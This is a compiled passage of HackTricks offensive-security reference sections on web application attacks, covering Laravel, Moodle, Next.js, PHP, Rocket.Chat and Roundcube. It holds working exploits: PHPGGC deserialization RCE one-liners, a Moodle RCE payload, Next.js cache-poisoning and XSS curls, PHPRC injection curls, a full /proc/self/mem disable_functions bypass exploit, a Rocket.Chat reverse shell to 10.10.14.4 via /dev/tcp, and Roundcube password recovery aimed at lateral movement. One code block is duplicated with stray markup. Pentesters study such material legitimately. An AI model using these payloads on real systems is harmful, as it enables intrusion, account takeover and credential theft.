2. Duplicate the same part but alter the field name so it already includes placeholder tokens (e.g., `files[0][__asterisk__payload]`) or nest another array (`files[0][alt][0]`). On vulnerable builds, that second part never gets validated but still becomes an `UploadedFile` entry.
3. Point the forged file to a PHP payload (`shell.php`, `.phar`, polyglot) and force the application to store it in a web-accessible disk (commonly `public/` once `php artisan storage:link` is enabled).

```bash
curl -sk https://target/upload \
  -F 'files[0]=@ok.png;type=image/png' \
  -F 'files[0][__asterisk__payload]=@shell.php;type=text/plain' \
  -F 'description=lorem'
```

Keep fuzzing key names (`files.__dot__0`, `files[0][0]`, `files[0][uuid]` …) until you find one that bypasses the validator but still gets written to disk; patched versions reject these crafted attribute names immediately.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Real-world vulnerable patterns

**Target:** N/A (reference: HACKTRICKS)

| Project | Vulnerable sink | Gadget chain |
|---------|-----------------|--------------|
| Invoice Ninja ≤v5 (CVE-2024-55555) | `/route/{hash}` → `decrypt($hash)` | Laravel/RCE13 |
| Snipe-IT ≤v6 (CVE-2024-48987) | `XSRF-TOKEN` cookie when `Passport::withCookieSerialization()` is enabled | Laravel/RCE9 |
| Crater  (CVE-2024-55556) | `SESSION_DRIVER=cookie` → `laravel_session` cookie | Laravel/RCE15 |

The exploitation workflow is always:
1. Obtain or brute-force the 32-byte `APP_KEY`.
2. Build a gadget chain with **PHPGGC** (for example `Laravel/RCE13`, `Laravel/RCE9` or `Laravel/RCE15`).
3. Encrypt the serialized gadget with **laravel_crypto_killer.py** and the recovered `APP_KEY`.
4. Deliver the ciphertext to the vulnerable `decrypt()` sink (route parameter, cookie, session …) to trigger **RCE**.

Below are concise one-liners demonstrating the full attack path for each real-world CVE mentioned above:

```bash
# Invoice Ninja ≤5 – /route/{hash}
php8.2 phpggc Laravel/RCE13 system id -b -f | \
  ./laravel_crypto_killer.py encrypt -k <APP_KEY> -v - | \
  xargs -I% curl "https://victim/route/%")</sup>

```bash
# Invoice Ninja ≤5 – /route/{hash}
php8.2 phpggc Laravel/RCE13 system id -b -f | \
  ./laravel_crypto_killer.py encrypt -k <APP_KEY> -v - | \
  xargs -I% curl "https://victim/route/%"

# Snipe-IT ≤6 – XSRF-TOKEN cookie
php7.4 phpggc Laravel/RCE9 system id -b | \
  ./laravel_crypto_killer.py encrypt -k <APP_KEY> -v - > xsrf.txt
curl -H "Cookie: XSRF-TOKEN=$(cat xsrf.txt)" https://victim/login

# Crater – cookie-based session
php8.2 phpggc Laravel/RCE15 system id -b > payload.bin
./laravel_crypto_killer.py encrypt -k <APP_KEY> -v payload.bin --session_cookie=<orig_hash> > forged.txt
curl -H "Cookie: laravel_session=<orig>; <cookie_name>=$(cat forged.txt)" https://victim/login
```
Root cause: N/A (reference technique, no target context)
```

> Source: HackTricks

---

## MeshCentral agent authentication flow

**Target:** N/A (reference: HACKTRICKS)

When emulating a MeshAgent, the public PoC used the following handshake against `/agent.ashx`:

1. Connect and recover the TLS certificate hash.
2. Send **Cmd 1** with a nonce and cert hash.
3. Send **Cmd 4** to trust the server / skip its signature validation.
4. Receive server **Cmd 1** nonce.
5. Send **Cmd 2** with the agent certificate and **RSA-SHA384** signature.
6. Send **Cmd 3** with agent info / metadata.
7. Wait for **Cmd 4** to confirm authentication.

Once authenticated, an attacker-controlled agent can update metadata fields that later reach the UI.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Pentest checklist

**Target:** N/A (reference: HACKTRICKS)

1. Fingerprint MeshCentral and inspect both `/agent.ashx` and `/control.ashx` traffic.
2. Test whether **agent-controlled fields** are reflected in device details, sharing dialogs, file-browser metadata, or permission dialogs.
3. On a compromised endpoint, check ACLs on **`MeshAgent.msh`** and **`MeshAgent.db`**.
4. If the browser UI uses WebSockets, capture the JSON actions and replay them after achieving XSS.
5. Check whether remote execution features allow **SYSTEM/root** execution (`runAsUser:0`).
6. Review command history/logs for suspicious `runcommands`, broad node enumeration, or the same command sent to many devices.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## DLL side-loading chain

**Target:** N/A (reference: HACKTRICKS)

1. Attacker writes `dllhijacked.dll`/`My7zdllhijacked.dll` next to a legitimate `7z.exe`.
2. SharePoint-spawned `w3wp.exe` launches `7z.exe`, which loads the malicious DLL because of Windows search order, invoking the ransomware entrypoint in memory.
3. A separate LockBit loader observed (`bbb.msi` ➜ `clink_x86.exe` ➜ `clink_dll_x86.dll`) decrypts shell-code and performs **DLL hollowing** into `d3dl1.dll` to run LockBit 3.0.

> [!INFO]
> The same static Tox ID found in X2ANYLOCK appears in leaked LockBit databases, suggesting affiliate overlap.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Calculated questions to RCE (authenticated teacher/trainer)

**Target:** N/A (reference: HACKTRICKS)

A much more interesting modern primitive was disclosed in 2024: on vulnerable branches fixed in **4.4.2 / 4.3.6 / 4.2.9 / 4.1.12**, a user who can **create or edit calculated questions** in a quiz can turn the answer formula into code execution.

Practical exploitation flow:

1. Open the quiz editor (`/mod/quiz/edit.php?cmid=<cmid>`) and collect `sesskey`, `courseContextId`, and the question `category`.
2. Create a **calculated** question via `/question/bank/editquestion/question.php`.
3. Set the malicious answer formula, for example:

```php
(1)->{system($_GET[chr(97)])}
```

4. Continue the wizard (`wizardnow=datasetdefinitions` --> `wizardnow=datasetitems`) until the question is saved.
5. Re-open the question URL and append `&a=id` (or any command) to execute it.

If Moodle tries to treat `{system($_GET[chr(97)])}` as a wildcard variable, edit the generated `select` element before submitting and force its selected value to `0` so the placeholder is **not** replaced during evaluation. Rapid7 also published a Metasploit module (`exploit/linux/http/moodle_rce`) that automates this flow.

If you need to build payloads under tighter character restrictions, check [these PHP payload-construction tricks](php-tricks-esp/README.md), as the same research used `acos(2)`, XOR-generated strings, and PHP variable functions to survive Moodle's validation logic.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Attack Scenario

**Target:** N/A (reference: HACKTRICKS)

1. **Attacker's Objective**: Perform a CSRF attack to delete a critical file (e.g., `admin/config.json`) by manipulating the `filePath`.
2. **Exploiting CSPT**:
   - **Malicious Input**: The attacker crafts a URL with a manipulated `filePath` such as `../deleteFile/config.json`.
   - **Resulting API Call**: The client-side code makes a request to `/api/files/../deleteFile/config.json`.
   - **Server's Handling**: If the server does not validate the `filePath`, it processes the request, potentially deleting or exposing sensitive files.
3. **Executing CSRF**:
   - **Crafted Link**: The attacker sends the victim a link or embeds a malicious script that triggers the download request with the manipulated `filePath`.
   - **Outcome**: The victim unknowingly executes the action, leading to unauthorized file access or deletion.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## `middleware.ts` / `middleware.js`

**Target:** N/A (reference: HACKTRICKS)

**Location:** Root of the project or within `src/`.

**Purpose:** Executes code in the server-side serverless function before a request is processed, allowing for tasks like authentication, redirects, or modifying responses.

**Execution Flow:**

1. **Incoming Request:** The middleware intercepts the request.
2. **Processing:** Performs operations based on the request (e.g., check authentication).
3. **Response Modification:** Can alter the response or pass control to the next handler.

**Example Use Cases:**

- Redirecting unauthenticated users.
- Adding custom headers.
- Logging requests.

**Sample Configuration:**

```typescript
// middleware.ts
import { NextResponse } from "next/server"
import type { NextRequest } from "next/server"

export function middleware(req: NextRequest) {
  const url = req.nextUrl.clone()
  if (!req.cookies.has("token")) {
    url.pathname = "/login"
    return NextResponse.redirect(url)
  }
  return NextResponse.next()
}

export const config = {
  matcher: ["/protected/:path*"],
}
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Other recent App Router issues (late 2025)

**Target:** N/A (reference: HACKTRICKS)

1. **RSC DoS & source disclosure (CVE-2025-55184 / CVE-2025-67779 / CVE-2025-55183)** – malformed Flight payloads can spin the RSC resolver into an infinite loop (pre-auth DoS) or force serialization of compiled Server Function code for other actions. App Router builds ≥13.3 are affected until patched; 15.0.x–16.0.x need the specific patch lines from the upstream advisory. Reuse the normal Server Action path but stream a `text/x-component` body with abusive `$` references. Behind a CDN the hung connection is kept open by cache timeouts, making the DoS cheap.
   - **Triage tip:** Unpatched targets return `500` with `E{"digest"` after malformed Flight payloads; patched builds return `400/200`. Test any endpoint already streaming Flight chunks (look for `Next-Action` headers or `text/x-component` responses) and replay with a modified payload.

2. **RSC cache poisoning (CVE-2025-49005, App Router 15.3.0–15.3.2)** – missing `Vary` let an `Accept: text/x-component` response get cached and served to browsers expecting HTML. A single priming request can replace the page with raw RSC payloads. PoC flow:
   ```bash
   # Prime CDN with an RSC response
   curl -k -H "Accept: text/x-component" "https://target/app/dashboard" > /dev/null
   # Immediately fetch without Accept (victim view)
   curl -k "https://target/app/dashboard" | head
   ```
   If the second response returns JSON Flight data instead of HTML, the route is poisonable. Purge cache after testing.

3. **Header reflection + RSC content-type confusion -> stored / 0-click SXSS** – Some App Router deployments mirror incoming request headers into the response (often via `middleware.ts` / `proxy.ts`). If an external CDN caches RSC variants and does not safely isolate `Vary: Rsc`, that “low impact” reflection can become cross-user XSS:
   - Send `Rsc: 1` to force a **dynamic** route to return the React Server Component payload instead of HTML. Dynamic routes are the interesting target because they reflect query parameters inside the Flight body after `__PAGE__`; prerendered routes are less useful and often expose `x-nextjs-prerender`.
   - If the reflected request headers let you pre-seed `Content-Type: text/html`, Next.js keeps the attacker value because it only sets the default RSC `text/x-component` type when no `Content-Type` is already present. The browser then parses the RSC payload as HTML instead of inert Flight data.
   - If the CDN stores that poisoned response, what looks like reflected XSS becomes **stored XSS via cache poisoning**. Query parameters commonly remain part of the cache key, so the exact payload URL becomes the retrieval key for later victims.
   - To remove the “victim must open the payload URL” requirement, poison a high-traffic page such as `/` with a reflected `Refresh: 0; https://target/path?<same-payload>` header. `Location` needs a `3xx` status, but `Refresh` works on cacheable `200` responses and can bounce users into the already-poisoned RSC entry.

Quick triage flow:
   ```bash
   # Stage 1: poison a dynamic route as HTML instead of text/x-component
   curl -isk -H 'Rsc: 1' -H 'Content-Type: text/html' \
     'https://target.tld/account?pwn=%3Cimg%20src=x%20onerror=alert(1)%3E'

# Stage 2: poison / with a cached browser-side redirect to the same key
   curl -isk -H 'Refresh: 0; https://target.tld/account?pwn=%3Cimg%20src=x%20onerror=alert(1)%3E' \
     'https://target.tld/'
   ```

Triage tips:
   - Compare the same route with and without `Rsc: 1`, then watch for `Content-Type`, `Vary: Rsc`, `CF-Cache-Status` / `X-Cache`, and unescaped query-string reflection after `__PAGE__`.
   - Test both dynamic and prerendered routes. If `x-nextjs-prerender` is present, move to a dynamic path.
   - Header-forwarding logic often lives in middleware/proxy matchers that exclude `_next/static`, `_next/image`, and `favicon.ico`, so static assets may not expose the same primitive.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Attack chain in Flight chunks

**Target:** N/A (reference: HACKTRICKS)

1. **Prototype pollution primitive:** Set `"then": "$1:__proto__:then"` so that the resolver writes a `then` function on `Object.prototype`. Any plain object processed afterwards becomes a thenable, letting the attacker influence async control flow inside RSC internals.
2. **Rebinding to the global `Function` constructor:** Point `_response._formData.get` at `"$1:constructor:constructor"`. During resolution, `object.constructor` → `Object`, and `Object.constructor` → `Function`, so future calls to `_formData.get()` actually execute `Function(...)`.
3. **Code execution via `_prefix`:** Place JavaScript source in `_response._prefix`. When the polluted `_formData.get` is invoked, the framework evaluates `Function(_prefix)(...)`, so the injected JS can run `require('child_process').exec()` or any other Node primitive.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## `express-session` Testing Notes

**Target:** N/A (reference: HACKTRICKS)

Common Express deployments use `express-session`, which signs the session identifier cookie but stores the real state server-side.

Useful checks:

- **Session fixation**: authenticate with a pre-login cookie and verify whether the SID stays the same after login
- **Weak secret rotation**: some deployments verify cookies with an array of old secrets, so previously valid signatures may continue to work
- **`saveUninitialized: true`**: the application stores new but unmodified sessions, increasing anonymous session volume. It does not create fixation by itself, but it supplies pre-authentication SIDs that make a failure to rotate the SID easier to test.
- **`MemoryStore`** is intentionally unsuitable for production: it leaks memory under many workloads, does not scale beyond one process, and loses sessions on restart.

A practical fixation workflow:

1. Obtain an anonymous session cookie from the target.
2. Send that cookie to a victim or authenticate with it yourself.
3. Check whether login binds the authenticated state to the existing SID.
4. If it does, replay the same cookie in a separate browser session.

If the application does not rotate or regenerate the session after authentication, test whether authenticated state remains bound to a SID chosen or learned before login. `req.session.regenerate()` is the middleware's built-in rotation primitive.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Exploitation workflow

**Target:** N/A (reference: HACKTRICKS)

1) Inspect httpd.conf for PerlModule/MOD_PERL handler scopes to find a resolvable path processed by the handler.
2) Send an unauthenticated request so the login redirect path is taken (type == "login").
3) Place shell metacharacters in the request-URI path so $r->uri() carries your payload into the command string.

Example HTTP PoC (path injection via ';')
```http
GET /ui/health;id HTTP/1.1
Host: target
Connection: close
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## RCE via Env Variables

**Target:** N/A (reference: HACKTRICKS)

If you find a vulnerability that allows you to **modify env variables in PHP** (and another one to upload files, although with more research maybe this can be bypassed), you could abuse this behaviour to get **RCE**.

- [**`LD_PRELOAD`**](../../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#ld_preload-and-ld_library_path): This env variable allows you load arbitrary libraries when executing other binaries (although in this case it might not work).
- **`PHPRC`** : Instructs PHP on **where to locate its configuration file**, usually called `php.ini`. If you can upload your own config file, then, use `PHPRC` to point PHP at it. Add an **`auto_prepend_file`** entry specifying a second uploaded file. This second file contains normal **PHP code, which is then executed** by the PHP runtime before any other code.
  1. Upload a PHP file containing our shellcode
  2. Upload a second file, containing an **`auto_prepend_file`** directive instructing the PHP preprocessor to execute the file we uploaded in step 1
  3. Set the `PHPRC` variable to the file we uploaded in step 2.
     - Get more info on how to execute this chain [**from the original report**](https://labs.watchtowr.com/cve-2023-36844-and-friends-rce-in-juniper-firewalls/).
- **PHPRC** - another option
  - If you **cannot upload files**, you could use in FreeBSD the "file" `/dev/fd/0` which contains the **`stdin`**, being the **body** of the request sent to the `stdin`:
    - `curl "http://10.12.72.1/?PHPRC=/dev/fd/0" --data-binary 'auto_prepend_file="/etc/passwd"'`
  - Or to get RCE, enable **`allow_url_include`** and prepend a file with **base64 PHP code**:
    - `curl "http://10.12.72.1/?PHPRC=/dev/fd/0" --data-binary $'allow_url_include=1\nauto_prepend_file="data://text/plain;base64,PD8KICAgcGhwaW5mbygpOwo/Pg=="'`
  - Technique [**from this report**](https://vulncheck.com/blog/juniper-cve-2023-36845).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Building the malicious extension

**Target:** N/A (reference: HACKTRICKS)

The classic route is still valid in the constrained environments described above:

1. Recreate the victim build as closely as possible
2. Use `phpize`, `./configure`, and `make` to build a shared extension
3. Export a PHP function such as `bypass_exec($cmd)` that wraps native command execution
4. Upload the compiled module into `extension_dir`
5. Load it with `dl()` and call the exported function

The primitive still exists; the hard part is finding a supported SAPI where it is reachable and landing a matching module in `extension_dir`.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Historical ImageTragick `disable_functions` Bypass via Imagick — Mitigations

**Target:** N/A (reference: HACKTRICKS)

1. **Patch/upgrade** – install a currently supported ImageMagick package carrying the vendor/distribution fixes. Upgrade Imagick as well, but remember that the affected parser/delegate code is in ImageMagick.
2. **Harden `policy.xml`** – for services processing untrusted images, consider denying all external delegates and allowing only the required web-safe modules. ImageMagick documents that its default security model is allow-unless-denied and that the last matching rule wins.

   ```xml
   <policy domain="delegate" rights="none" pattern="*"/>
   <policy domain="coder" name="MVG" rights="none"/>
   <policy domain="coder" name="MSL" rights="none"/>
   <policy domain="coder" name="URL" rights="none"/>
   <policy domain="coder" name="VIDEO" rights="none"/>
   <policy domain="coder" name="PS" rights="none"/>
   <policy domain="coder" name="TEXT" rights="none"/>
   ```

3. **Remove the extension**  on untrusted hosting environments.  In most web stacks `GD` or `Imagick` is not strictly required.
4. Treat `disable_functions` only as *defence-in-depth* – never as a primary sandboxing mechanism.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Why does it work?

**Target:** N/A (reference: HACKTRICKS)

1. `Imagick::readImage()` invokes the linked ImageMagick parsing stack, which can invoke an external delegate for selected URL/coder operations. Determine whether the deployment reaches linked-library functionality, an external `convert`/`magick` command, or another delegate path rather than assuming one architecture.
2. The MVG script sets the *fill* to an external URI. In affected ImageMagick versions, insufficient filtering lets shell metacharacters escape into a delegate command and reach a shell.
3. The delegate command is not a call to PHP's disabled `exec`/`system` functions. `open_basedir` governs PHP's own filesystem operations rather than an already-started delegate process, and `safe_mode` is historical and was removed in PHP 5.4.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## `disable_functions` Bypass via `/proc/self/mem`

**Target:** N/A (reference: HACKTRICKS)

This historical x86-64 Linux technique parses the PHP executable and its loaded libc, finds the `open` relocation, and rewrites that process-memory slot with the address of `system`. A later call such as `readfile('/usr/bin/id')` then reaches `system('/usr/bin/id')` instead of `open`. The original exploit and its assumptions are preserved below.

The technique is highly build-dependent. It expects Linux 2.6.39 or later (the upstream README's `2.98` is a typo), a writable `/proc/self/mem`, readable `/proc/self/maps`, an x86-64 ELF layout compatible with this parser, a suitable non-PIE/relocation address, compatible libc symbol names, and no effective `open_basedir` restriction on the required paths. PHP-CGI/PHP-FPM was the intended target; modern kernels, distributions, hardening, PIE/full RELRO, containers, SELinux/AppArmor, or a different SAPI can break it.

```php
<?php
/*
1. Linux kernel >= 2.6.39 (the original README says 2.98)
2. PHP-CGI or PHP-FPM; the original author notes that modern mod_php setups
   may not retain the required /proc/self/mem access
3. Written for x86-64; offsets and ELF parsing need changes for 32-bit
4. open_basedir=Off, or access to the required /lib and /proc paths
*/
/*
$libc_ver:
beched@linuxoid ~ $ php -r 'readfile("/proc/self/maps");' | grep libc
7f3dfa609000-7f3dfa7c4000 r-xp 00000000 08:01 9831386                    /lib/x86_64-linux-gnu/libc-2.19.so
$open_php:
beched@linuxoid ~ $ objdump -R /usr/bin/php | grep '\sopen$'
0000000000e94998 R_X86_64_JUMP_SLOT  open
$system_offset and $open_offset:
beched@linuxoid ~ $ readelf -s /lib/x86_64-linux-gnu/libc-2.19.so | egrep "\s(system|open)@@"
  1337: 0000000000046530    45 FUNC    WEAK   DEFAULT   12 system@@GLIBC_2.2.5
  1679: 00000000000ec150    90 FUNC    WEAK   DEFAULT   12 open@@GLIBC_2.2.5
*/
function packlli($value) {
    $higher = ($value & 0xffffffff00000000) >> 32;
    $lower = $value & 0x00000000ffffffff;
    return pack('V2', $lower, $higher);
}
function unp($value) {
    return hexdec(bin2hex(strrev($value)));
}
function parseelf($bin_ver, $rela = false) {
    $bin = file_get_contents($bin_ver);
    $e_shoff = unp(substr($bin, 0x28, 8));
    $e_shentsize = unp(substr($bin, 0x3a, 2));
    $e_shnum = unp(substr($bin, 0x3c, 2));
    $e_shstrndx = unp(substr($bin, 0x3e, 2));
    for($i = 0; $i < $e_shnum; $i += 1) {
        $sh_type = unp(substr($bin, $e_shoff + $i * $e_shentsize + 4, 4));
        if($sh_type == 11) { // SHT_DYNSYM
            $dynsym_off = unp(substr($bin, $e_shoff + $i * $e_shentsize + 24, 8));
            $dynsym_size = unp(substr($bin, $e_shoff + $i * $e_shentsize + 32, 8));
            $dynsym_entsize = unp(substr($bin, $e_shoff + $i * $e_shentsize + 56, 8));
        }
        elseif(!isset($strtab_off) && $sh_type == 3) { // SHT_STRTAB
            $strtab_off = unp(substr($bin, $e_shoff + $i * $e_shentsize + 24, 8));
            $strtab_size = unp(substr($bin, $e_shoff + $i * $e_shentsize + 32, 8));
        }
        elseif($rela && $sh_type == 4) { // SHT_RELA
            $relaplt_off = unp(substr($bin, $e_shoff + $i * $e_shentsize + 24, 8));
            $relaplt_size = unp(substr($bin, $e_shoff + $i * $e_shentsize + 32, 8));
            $relaplt_entsize = unp(substr($bin, $e_shoff + $i * $e_shentsize + 56, 8));
        }
    }
    if($rela) {
        for($i = $relaplt_off; $i < $relaplt_off + $relaplt_size; $i += $relaplt_entsize) {
            $r_offset = unp(substr($bin, $i, 8));
            $r_info = unp(substr($bin, $i + 8, 8)) >> 32;
            $name_off = unp(substr($bin, $dynsym_off + $r_info * $dynsym_entsize, 4));
            $name = '';
            $j = $strtab_off + $name_off - 1;
            while($bin[++$j] != "\0") {
                $name .= $bin[$j];
            }
            if($name == 'open') {
                return $r_offset;
            }
        }
    }
    else {
        for($i = $dynsym_off; $i < $dynsym_off + $dynsym_size; $i += $dynsym_entsize) {
            $name_off = unp(substr($bin, $i, 4));
            $name = '';
            $j = $strtab_off + $name_off - 1;
            while($bin[++$j] != "\0") {
                $name .= $bin[$j];
            }
            if($name == '__libc_system') {
                $system_offset = unp(substr($bin, $i + 8, 8));
            }
            if($name == '__open') {
                $open_offset = unp(substr($bin, $i + 8, 8));
            }
        }
        return array($system_offset, $open_offset);
    }
}
echo "[*] PHP disable_functions procfs bypass (coded by Beched, RDot.Org)\n";
if(strpos(php_uname('a'), 'x86_64') === false) {
    echo "[-] This exploit is for x64 Linux. Exiting\n";
    exit;
}
if(version_compare(preg_replace('/-.*/', '', php_uname('r')), '2.6.39', '<')) {
    echo "[-] Kernel predates 2.6.39. This technique will not work\n";
}
echo "[*] Trying to get open@plt offset in PHP binary\n";
$open_php = parseelf('/proc/self/exe', true);
if($open_php == 0) {
    echo "[-] Failed. Exiting\n";
    exit;
}
echo '[+] Offset is 0x' . dechex($open_php) . "\n";
$maps = file_get_contents('/proc/self/maps');
preg_match('#\s+(/.+libc\-.+)#', $maps, $r);
echo "[*] Libc location: $r[1]\n";
echo "[*] Trying to get open and system symbols from Libc\n";
list($system_offset, $open_offset) = parseelf($r[1]);
if($system_offset == 0 or $open_offset == 0) {
    echo "[-] Failed. Exiting\n";
    exit;
}
echo "[+] Got them. Seeking for address in memory\n";
$mem = fopen('/proc/self/mem', 'rb');
fseek($mem, $open_php);
$open_addr = unp(fread($mem, 8));
echo '[*] open@plt addr: 0x' . dechex($open_addr) . "\n";
$libc_start = $open_addr - $open_offset;
$system_addr = $libc_start + $system_offset;
echo '[*] system@plt addr: 0x' . dechex($system_addr) . "\n";
echo "[*] Rewriting open@plt address\n";
$mem = fopen('/proc/self/mem', 'wb');
fseek($mem, $open_php);
if(fwrite($mem, packlli($system_addr))) {
    echo "[+] Address written. Executing cmd\n";
    readfile('/usr/bin/id');
    exit;
}

…
Root cause: N/A (reference technique, no target context)
```

> Source: HackTricks

---

## Exploitation steps

**Target:** N/A (reference: HACKTRICKS)

1. Collect any registered customer email (admin is separate and not affected by this flow).
2. Send an unauthenticated POST to the controller with `orderID` plus the victim email in `order.payer.email_address`.
3. Capture the returned session cookies. In the demonstrated flow, the customer context is updated even when the endpoint later returns `500`, allowing access to the victim's storefront account. Depending on the data and actions exposed by that shop, this can disclose the customer's personally identifiable information or permit purchases through payment methods already available to the account.

```http
POST /module/ps_checkout/ExpressCheckout HTTP/1.1
Host: <target>
Content-Type: application/json
Content-Length: 72

{"orderID":"1","order":{"payer":{"email_address":"victim@example.com"}}}
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Root-cause chain

**Target:** N/A (reference: HACKTRICKS)

The reusable bug pattern is **client-selected authentication state plus fail-open null handling**. Trace every branch from the public endpoint to the point where a full session is minted; do not assume that reaching an “MFA response” handler proves completion of the password step. The vulnerable chain is:

1. Supplying `tfa-challenge` selects the second-factor branch and prevents execution from reaching the realm plugin's password validator.
2. For accounts without the legacy `keys` field, `user_get_tfa()` returns `undef` before loading the modern `priv/tfa.cfg` object.
3. `authenticate_2nd_new_do()` sees the undefined configuration and returns before `verify_ticket($tfa_challenge, 0, $username)` can validate the challenge signature and user binding.
4. The caller interprets the missing pending-TFA value as authentication complete and mints a full ticket for the attacker-selected identity.

This suggests several general code-review and black-box tests: force later authentication states without first completing earlier states; mutate signed challenge fields to empty, arbitrary, cross-user, expired, and replayed values; test accounts with absent, empty, disabled, migrated, and directory-synchronized MFA metadata; and verify that every null/error result fails closed before session creation.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Historical Webhook Sandbox Escape

**Target:** N/A (reference: HACKTRICKS)

Rocket.Chat supports incoming and outgoing integrations with custom JavaScript. Current documentation states that these scripts run in an isolated VM, so administrative access and the ability to create an integration do **not** by themselves imply host command execution.

Older lab deployments have allowed an administrator to escape the integration-script context by recovering Node.js `require` through the `console` constructor. Historically, both incoming and outgoing integrations exposed custom-script fields, although the workflow below uses an incoming webhook. The payload was demonstrated against the Hack The Box *Talkative* environment; do not assume that it applies to a current Rocket.Chat release.

The relevant administration area is **Administration > Integrations > Incoming**, historically reachable at `/admin/integrations/incoming`:

<figure><img src="../../images/image (266).png" alt="Rocket.Chat incoming integrations administration page"><figcaption></figcaption></figure>

1. Open **Administration > Integrations** and create an **Incoming WebHook**.
2. Configure an existing destination channel and an existing **Post as** user.

<figure><img src="../../images/image (905).png" alt="Rocket.Chat incoming webhook channel and user configuration"><figcaption></figcaption></figure>

3. Enable the script and, in an authorized lab, test a payload such as:

<figure><img src="../../images/image (572).png" alt="Rocket.Chat incoming webhook script editor"><figcaption></figcaption></figure>

```javascript
const require = console.log.constructor("return process.mainModule.require")()
const { exec } = require("child_process")
exec("bash -c 'bash -i >& /dev/tcp/10.10.14.4/9001 0>&1'")
```

4. Save the integration and copy its generated webhook URL.

<figure><img src="../../images/image (937).png" alt="Generated Rocket.Chat incoming webhook URL"><figcaption></figcaption></figure>

5. Request the URL to invoke the incoming webhook and observe the configured listener.

If `require`, `process.mainModule`, or `child_process` is unavailable, the sandbox is behaving differently and this historical payload does not apply. Record the exact Rocket.Chat version and deployment configuration before drawing a conclusion.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Desanitization and unsafe attachments

**Target:** N/A (reference: HACKTRICKS)

In versions through 1.5.7 and 1.6.7, `message_body()` sanitized an HTML message and then passed it to `html4inline()`. That second step parsed legacy `<body>` attributes with regular expressions. An attacker could create an unbalanced quote during this **post-sanitization** step and turn previously inert text into an event handler. An `onanimationstart` handler could use an animation already present in Roundcube's CSS, so merely viewing the message was enough to execute JavaScript in the authenticated origin.

The related attachment path trusted unsafe MIME types. A CSS filtering weakness could disclose the message or attachment identifier and create a large overlay link. After the victim clicked the message pane, the attacker-controlled attachment opened as active content. More importantly, a JavaScript attachment was same-origin and served from a root-level query-string route. This allowed an XSS payload to register it as a service worker with broad scope. The worker could then modify later Roundcube responses across page loads and browser restarts.

Useful checks in an authorized test mailbox follow directly from these rendering and attachment primitives.

1. Send a corpus of HTML, SVG, CSS, `text/enriched`, TNEF (`winmail.dat`) and unusual attachment MIME types.
2. Compare the raw MIME with the final DOM. Look for attributes or URLs created **after** the sanitizer ran.
3. Inspect attachment responses. Active types should not be rendered inline without a restrictive CSP.
4. In browser developer tools, inspect **Application -> Service Workers** and **Storage**. An unexpected worker controlling the Roundcube origin is persistent compromise, not only a one-time XSS.

```bash
# Repeat with the authenticated attachment URL copied from the test mailbox
curl -sk -b roundcube.cookies -D - -o /dev/null \
  'https://mail.example.tld/?_task=mail&_action=get&_mbox=INBOX&_uid=UID&_part=PART'
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Post‑exploitation: recover IMAP passwords from Roundcube sessions

**Target:** N/A (reference: HACKTRICKS)

Roundcube stores the current user's IMAP password as an encrypted value in its session. With both session-backend access and the server-side `des_key`/cipher configuration, an assessor can decrypt active-session credentials. The default cipher is historically `DES-EDE3-CBC`, but `cipher_method` is configurable (for example, AES-256-CBC), so do not assume every installation uses 3DES.

1) Read the DB DSN, encryption key, and cipher configuration

config/config.inc.php typically contains:

```php
$config['db_dsnw'] = 'mysql://roundcube:DB_PASS@localhost/roundcube';
$config['des_key'] = 'rcmail-!24ByteDESkey*Str'; // 24‑byte key (3DES)
```

2) Connect to DB and dump sessions

```bash
mysql -u roundcube -p roundcube
# or: mysql -u roundcube -pDB_PASS roundcube

mysql> SELECT id, created, changed, vars FROM session\G
```

The `session.vars` field contains serialized session state. Locate the encrypted password value (commonly the `_password` session key) and pass that ciphertext—not the entire serialized `vars` value—to the matching Roundcube decrypt routine.

3) Locate the password field

A quick first step is to inspect the serialized field for the password key. Exact serialization depends on the Roundcube/PHP session handler:

```bash
printf '%s' 'SESSION_VARS_VALUE' | tr ';' '\n' | grep -i password
```

4) Decrypt using Roundcube’s helper

Roundcube ships a CLI that uses the same rcmail->decrypt() logic and the configured des_key:

```bash
cd /var/www/html/roundcube
./bin/decrypt.sh CIPHERTEXT_BASE64
# -> prints plaintext
```

5) Manual decryption (optional; default 3DES example)

- Ciphertext format: Base64( IV(8B) || CT )
- Alg: 3DES-CBC, key length 24B, PKCS#7 padding

```python
from base64 import b64decode
iv_ct = b64decode('hcVCSNXOYgUXvhArn1a1OHJtDck+CFME')
iv, ct = iv_ct[:8], iv_ct[8:]
print(iv.hex(), ct.hex())
# decrypt(ct) with key = $config['des_key'], IV = iv
```

Common locations
- DB table: session (users table maps login names to IDs)
- Config path: /var/www/html/roundcube/config/config.inc.php

Operational use
- Older session rows often contain prior users’ IMAP passwords; decrypt multiple entries to laterally move into other mailboxes
- Try recovered credentials against SSH or other services if credential reuse is suspected
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Basecamp `google_sign_in` open redirect chain (CVE-2025-57821)

**Target:** N/A (reference: HACKTRICKS)

The `google_sign_in` gem before 1.3.0 performed an incomplete same-origin check on its persisted post-authentication redirect URL. A malformed URL could pass that check and redirect the user to another origin, potentially exposing authentication information such as a token.

Exploit flow:

1. First obtain a separate primitive that can inject arbitrary data into the application's cookie-backed session. The maintainer advisory states there is no known vector when session state is stored in a database.
2. Inject the malformed redirect value into the session/flash state used by `google_sign_in`.
